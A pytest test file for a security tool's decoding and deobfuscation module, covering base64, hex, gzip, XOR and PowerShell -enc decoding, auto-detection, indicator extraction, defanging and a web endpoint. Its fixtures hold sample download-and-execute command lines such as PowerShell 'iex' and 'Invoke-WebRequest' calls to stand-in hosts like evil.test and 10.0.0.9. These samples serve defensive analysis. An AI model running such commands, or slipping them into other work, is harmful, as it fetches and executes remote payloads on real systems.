"""Phase 4B: the decode / deobfuscation lab."""

from __future__ import annotations

import base64
import gzip

import pytest

from checker.decode import operations as ops
from checker.decode.magic import apply_chain, magic


def b64(data: bytes) -> bytes:
    return base64.b64encode(data)


# --- individual operations ----------------------------------------------------------
def test_structural_ops() -> None:
    assert ops.from_base64(b64(b"hello world!!")) == b"hello world!!"
    assert ops.from_hex(b"68656c6c6f") == b"hello"
    assert ops.from_hex(b"0x68 65 6c") == b"hel"
    assert ops.from_base32(base64.b32encode(b"secretdata")) == b"secretdata"
    assert ops.from_url(b"a%20b%2Fc") == b"a b/c"
    assert ops.from_gzip(gzip.compress(b"payload")) == b"payload"
    assert ops.from_charcode(b"104, 105, 33") == b"hi!"
    assert ops.rot13(b"uryyb") == b"hello"
    assert ops.jwt_decode(b"eyJhIjoxfQ.eyJiIjoyfQ.sig") is not None


def test_powershell_enc() -> None:
    cmd = "Invoke-WebRequest http://evil.test/x"
    enc = base64.b64encode(cmd.encode("utf-16-le"))
    assert ops.powershell_enc(enc) == cmd.encode("utf-8")
    # plain base64 of ASCII (no UTF-16 nulls) must NOT be taken as powershell
    assert ops.powershell_enc(base64.b64encode(b"plain ascii here")) is None


def test_ops_reject_non_applicable() -> None:
    assert ops.from_base64(b"!!!not base64!!!") is None
    assert ops.from_gzip(b"not gzip") is None
    assert ops.from_hex(b"xyz") is None
    assert ops.from_charcode(b"not numbers") is None


def test_xor_picks_the_text_key() -> None:
    plain = b"powershell -nop -w hidden iex http://evil.test/c2"
    assert ops.xor_single_byte(bytes(b ^ 0x4D for b in plain)) == plain


# --- magic auto-decode --------------------------------------------------------------
@pytest.mark.parametrize(
    ("make", "expect_recipe", "expect_in"),
    [
        (lambda p: b64(p), "Base64", b"http://evil.test"),
        (lambda p: b64(gzip.compress(p)), "Base64 → Gzip", b"http://evil.test"),
        (lambda p: p.hex().encode(), "Hex", b"http://evil.test"),
        (lambda p: b64(b64(p)), "Base64 → Base64", b"http://evil.test"),
        (lambda p: bytes(b ^ 0x5A for b in p), "XOR (single-byte)", b"http://evil.test"),
        (lambda p: bytes(b ^ 0x5A for b in p).hex().encode(), "Hex → XOR (single-byte)", b"http"),
        (lambda p: b64(bytes(b ^ 0x2A for b in p)), "Base64 → XOR (single-byte)", b"http"),
    ],
)
def test_magic_decodes_layers(make, expect_recipe: str, expect_in: bytes) -> None:  # type: ignore[no-untyped-def]
    payload = b"iex http://evil.test/stage2 powershell downloadstring"
    result = magic(make(payload))
    assert result.decoded
    assert result.recipe_str == expect_recipe
    assert expect_in.decode() in result.output.replace("[", "").replace("]", "").replace(
        "hxxp", "http"
    )


def test_magic_extracts_indicators() -> None:
    enc = base64.b64encode("powershell curl http://10.0.0.9/a.exe".encode("utf-16-le"))
    result = magic(enc)
    assert result.decoded and result.recipe_str == "PowerShell -enc"
    assert any("10[.]0[.]0[.]9" in i.value for i in result.indicators)


def test_magic_leaves_plain_text_alone() -> None:
    result = magic(b"a normal syslog line, user logged in at 10:00, nothing encoded")
    assert not result.decoded and result.note


def test_magic_does_not_misdecode_random_base64_charset() -> None:
    # Valid base64 charset but decodes to binary garbage -> should not be reported.
    result = magic(b"VGhpc2lzdGhpc2lzdGhpc2lzdGhpcw")
    assert not result.decoded


def test_magic_output_is_defanged() -> None:
    result = magic(b64(b"visit http://evil.com now"))
    assert "hxxp://evil[.]com" in result.output and "http://evil.com" not in result.output


def test_magic_is_bounded_and_fast() -> None:
    import time

    started = time.perf_counter()
    magic(b64(b"A" * 200_000))
    # Guards against runaway search, not raw speed: ~2s locally, ~5s on CI runners.
    assert time.perf_counter() - started < 15


# --- manual recipe ------------------------------------------------------------------
def test_apply_chain() -> None:
    data = b64(gzip.compress(b"cmd /c whoami"))
    result = apply_chain(data, ["base64", "gzip"])
    assert result.decoded and "cmd /c whoami" in result.output


def test_apply_chain_reports_bad_step() -> None:
    result = apply_chain(b"not base64 at all !!!", ["base64"])
    assert not result.decoded and result.note and "could not be applied" in result.note

    unknown = apply_chain(b"x", ["nope"])
    assert "Unknown operation" in (unknown.note or "")


# --- HUD endpoint -------------------------------------------------------------------
def test_web_decode(crack_web) -> None:  # type: ignore[no-untyped-def]
    enc = base64.b64encode("iex http://evil.test/x".encode("utf-16-le")).decode()
    data = crack_web.post("/api/decode", json={"text": enc}).json()
    assert data["decoded"] and data["recipe"][0]["op"] == "powershell"
    assert "hxxp://evil[.]test/x" in data["output"]
    assert data["indicators"][0]["type"] == "url"


def test_web_decode_manual_recipe(crack_web) -> None:  # type: ignore[no-untyped-def]
    data = crack_web.post(
        "/api/decode",
        json={"text": base64.b64encode(b"hello world").decode(), "recipe": ["base64"]},
    ).json()
    assert data["decoded"] and data["output"] == "hello world"


def test_web_decode_requires_csrf(crack_web) -> None:  # type: ignore[no-untyped-def]
    resp = crack_web.post("/api/decode", json={"text": "x"}, headers={"x-requested-with": ""})
    assert resp.status_code == 403
